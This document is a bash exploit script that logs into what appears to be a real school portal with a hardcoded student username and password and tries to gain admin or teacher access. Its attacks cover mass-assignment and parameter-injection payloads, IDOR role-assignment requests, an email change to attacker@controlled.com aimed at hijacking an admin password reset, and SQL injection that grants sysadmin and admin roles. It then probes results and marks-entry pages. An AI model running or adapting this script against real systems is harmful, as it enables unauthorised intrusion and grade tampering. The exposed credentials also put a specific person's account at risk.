#!/bin/bash
# Exploit Known ASP.NET Vulnerabilities for Privilege Escalation

BASE_URL="https://portal.cloudcampus24.com"
COOKIE_FILE="/tmp/aspnet_vuln_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
RED='\033[0;31m'
NC='\033[0m'

# Login
csrf=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)
curl -s -k -L -X POST -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=DHA570292@dcc&Password=Byazid129&__RequestVerificationToken=${csrf}" \
    --cookie-jar "$COOKIE_FILE" --cookie "$COOKIE_FILE" \
    "${BASE_URL}/UserAuth/Login" > /dev/null

echo "================================================================================"
printf "${CYAN}ASP.NET Vulnerability Exploitation for Privilege Escalation${NC}\n"
echo "================================================================================"
echo ""

# ATTACK 1: Mass Assignment / Over-Posting Attack
printf "${YELLOW}[ATTACK 1] Mass Assignment / Over-Posting${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to add admin role via mass assignment${NC}\n\n"

# Get fresh CSRF token
csrf_fresh=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)

# Try to update profile with additional fields for role assignment
mass_assignment_payloads=(
    # Try to set IsAdmin flag
    "Name=Test&Email=test@test.com&IsAdmin=true&Role=Admin&RoleId=1&__RequestVerificationToken=${csrf_fresh}"
    
    # Try to set Roles collection
    "Name=Test&Roles=Admin&Roles=Teacher&IsAdmin=true&__RequestVerificationToken=${csrf_fresh}"
    
    # Try ClaimType manipulation
    "Name=Test&ClaimType=Role&ClaimValue=Admin&__RequestVerificationToken=${csrf_fresh}"
    
    # Try to add admin to roles collection
    "Name=Test&UserRoles[0].RoleId=1&UserRoles[0].Role=Admin&__RequestVerificationToken=${csrf_fresh}"
)

for payload in "${mass_assignment_payloads[@]}"; do
    printf "${YELLOW}[*] Testing mass assignment payload...${NC}\n"
    
    response=$(curl -s -k -X POST --cookie "$COOKIE_FILE" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "$payload" \
        "${BASE_URL}/UserProfile/Update")
    
    if echo "$response" | grep -qi "success\|updated\|saved"; then
        printf "${GREEN}[+] Update successful, checking if role was assigned...${NC}\n"
        
        # Check dashboard for admin features
        dashboard=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/")
        
        if echo "$dashboard" | grep -Eqi "admin.*panel|administration|user.*management"; then
            printf "${GREEN}[!!!] PRIVILEGE ESCALATION SUCCESSFUL!${NC}\n"
            printf "${GREEN}[!!!] Account now has admin privileges!${NC}\n"
            echo "$dashboard" | grep -Ei "admin|management" | head -10
            break
        fi
    fi
done

# ATTACK 2: ASP.NET Identity Cookie Manipulation
printf "\n${YELLOW}[ATTACK 2] ASP.NET Identity Cookie Tampering${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Analyzing authentication cookies...${NC}\n\n"

# Get current cookies
cat "$COOKIE_FILE" | grep -v "^#"

# Try to manipulate .ASPXAUTH cookie if it exists
auth_cookie=$(cat "$COOKIE_FILE" | grep ".ASPXAUTH" | awk '{print $7}')

if [ -n "$auth_cookie" ]; then
    printf "${GREEN}[+] Found .ASPXAUTH cookie${NC}\n"
    printf "${CYAN}    Cookie: ${auth_cookie:0:50}...${NC}\n\n"
    
    # Try decoding
    printf "${YELLOW}[*] Attempting to decode authentication cookie...${NC}\n"
    
    # ASP.NET cookies are usually base64 encoded and encrypted
    decoded=$(echo "$auth_cookie" | base64 -d 2>/dev/null)
    if [ $? -eq 0 ]; then
        printf "${GREEN}[+] Cookie decoded (but likely encrypted)${NC}\n"
    fi
fi

# ATTACK 3: Hidden Field Manipulation
printf "\n${YELLOW}[ATTACK 3] Hidden Field & Parameter Injection${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Testing hidden field manipulation in forms...${NC}\n\n"

# Get a page with forms
profile_page=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull")
echo "$profile_page" > /tmp/profile_for_analysis.html

# Extract hidden fields
hidden_fields=$(echo "$profile_page" | grep -Eo '<input[^>]*type="hidden"[^>]*>' | \
    grep -Eo 'name="[^"]*".*value="[^"]*"')

if [ -n "$hidden_fields" ]; then
    printf "${GREEN}[+] Found hidden fields:${NC}\n"
    echo "$hidden_fields" | head -10 | sed 's/^/    /'
    echo ""
fi

# Try injecting IsAdmin, Role, etc. in POST requests
printf "${YELLOW}[*] Injecting admin parameters in POST requests...${NC}\n\n"

injection_attempts=(
    "/UserProfile/Update"
    "/Student/StudentProfile/Update"
    "/api/account/update"
)

for endpoint in "${injection_attempts[@]}"; do
    printf "${YELLOW}Testing: ${endpoint}${NC}\n"
    
    response=$(curl -s -k -X POST --cookie "$COOKIE_FILE" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "IsAdmin=true&Role=Admin&UserRole=Administrator&RoleId=1&IsTeacher=true&CanEditResults=true&__RequestVerificationToken=${csrf_fresh}" \
        "${BASE_URL}${endpoint}")
    
    if echo "$response" | grep -qi "success"; then
        printf "${GREEN}[+] Request accepted!${NC}\n"
    fi
done

# ATTACK 4: Insecure Direct Object Reference for Role Assignment
printf "\n${YELLOW}[ATTACK 4] IDOR for Role Assignment${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to assign roles via IDOR...${NC}\n\n"

# Try to access role assignment endpoints with our user ID
role_endpoints=(
    "/Admin/AssignRole?userId=DHA570292@dcc&role=Admin"
    "/User/SetRole?userId=DHA570292@dcc&roleId=1"
    "/api/users/DHA570292@dcc/roles"
    "/api/account/DHA570292@dcc/addrole"
)

for endpoint in "${role_endpoints[@]}"; do
    printf "${YELLOW}[*] Testing: ${endpoint}${NC}\n"
    
    # Try GET
    response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    
    # Try POST
    post_response=$(curl -s -k -X POST --cookie "$COOKIE_FILE" \
        -H "Content-Type: application/json" \
        -d '{"userId":"DHA570292@dcc","role":"Admin"}' \
        "${BASE_URL}${endpoint}")
    
    if echo "$response$post_response" | grep -qi "success\|assigned\|added"; then
        printf "${GREEN}[+] Possible role assignment!${NC}\n"
        echo "$response$post_response" | head -20
    fi
done

# ATTACK 5: JWT Token Manipulation (if JWT is used)
printf "\n${YELLOW}[ATTACK 5] JWT Token Analysis${NC}\n"
echo "================================================================================"
echo ""

# Check for JWT tokens in cookies or headers
jwt_found=false

for cookie_line in $(cat "$COOKIE_FILE" | grep -v "^#"); do
    cookie_value=$(echo "$cookie_line" | awk '{print $7}')
    
    # JWT tokens have format: header.payload.signature
    if echo "$cookie_value" | grep -Eq "^eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$"; then
        printf "${GREEN}[+] Found JWT token!${NC}\n"
        printf "${CYAN}    Token: ${cookie_value:0:50}...${NC}\n\n"
        
        # Decode JWT payload
        payload=$(echo "$cookie_value" | cut -d'.' -f2)
        decoded_payload=$(echo "$payload" | base64 -d 2>/dev/null)
        
        if [ $? -eq 0 ]; then
            printf "${GREEN}[+] Decoded JWT payload:${NC}\n"
            echo "$decoded_payload" | jq . 2>/dev/null || echo "$decoded_payload"
            echo ""
        fi
        
        jwt_found=true
    fi
done

if [ "$jwt_found" = false ]; then
    printf "${YELLOW}[-] No JWT tokens found${NC}\n"
fi

# ATTACK 6: Account Takeover via Email Change
printf "\n${YELLOW}[ATTACK 6] Email Change for Password Reset${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to change email to gain password reset access...${NC}\n\n"

# Try to change email to our controlled email
email_change_response=$(curl -s -k -X POST --cookie "$COOKIE_FILE" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "NewEmail=attacker@controlled.com&__RequestVerificationToken=${csrf_fresh}" \
    "${BASE_URL}/UserProfile/ChangeEmail")

if echo "$email_change_response" | grep -qi "success\|updated\|changed"; then
    printf "${GREEN}[+] Email change might be successful!${NC}\n"
    printf "${CYAN}[*] Could now request password reset for Admin@dcc to attacker@controlled.com${NC}\n"
fi

# ATTACK 7: Database Direct Modification via Stored Procedures
printf "\n${YELLOW}[ATTACK 7] Stored Procedure Execution Attempt${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to execute stored procedures...${NC}\n\n"

sp_payloads=(
    "'; EXEC sp_addrolemember 'db_owner', 'DHA570292@dcc'--"
    "'; EXEC sp_addsrvrolemember 'DHA570292@dcc', 'sysadmin'--"
    "'; UPDATE AspNetUsers SET IsAdmin=1 WHERE UserName='DHA570292@dcc'--"
    "'; INSERT INTO AspNetUserRoles VALUES ((SELECT Id FROM AspNetUsers WHERE UserName='DHA570292@dcc'), (SELECT Id FROM AspNetRoles WHERE Name='Admin'))--"
)

for payload in "${sp_payloads[@]}"; do
    printf "${YELLOW}[*] Testing: ${payload:0:60}...${NC}\n"
    
    response=$(curl -s -k --cookie "$COOKIE_FILE" \
        "${BASE_URL}/UserProfile/ProfileFull?id=$(echo $payload | jq -sRr @uri)")
    
    if echo "$response" | grep -qi "success\|executed"; then
        printf "${GREEN}[+] Stored procedure might have executed!${NC}\n"
    fi
done

# Check if any privileges changed
printf "\n${YELLOW}[*] Final Check: Testing for elevated privileges...${NC}\n"
echo "================================================================================"
echo ""

# Test admin endpoints
admin_test_endpoints=(
    "/Admin"
    "/Administration"
    "/UserManagement"
    "/Result/Entry"
    "/Marks/Entry"
)

has_admin=false

for endpoint in "${admin_test_endpoints[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    status=$(echo "$response" | tail -1)
    
    if [ "$status" = "200" ]; then
        content=$(echo "$response" | head -n -1)
        if echo "$content" | grep -qi "admin\|management\|entry" && \
           ! echo "$content" | grep -qi "error\|not found\|forbidden"; then
            printf "${GREEN}[!!!] ACCESS GRANTED: ${endpoint}${NC}\n"
            has_admin=true
        fi
    fi
done

if [ "$has_admin" = true ]; then
    printf "\n${GREEN}[!!!] PRIVILEGE ESCALATION SUCCESSFUL!${NC}\n"
    printf "${GREEN}[!!!] Student account now has admin/teacher access!${NC}\n"
else
    printf "\n${RED}[-] No privilege escalation achieved${NC}\n"
fi

echo ""
echo "================================================================================"
printf "${CYAN}ASP.NET Vulnerability Testing Complete${NC}\n"
echo "================================================================================"
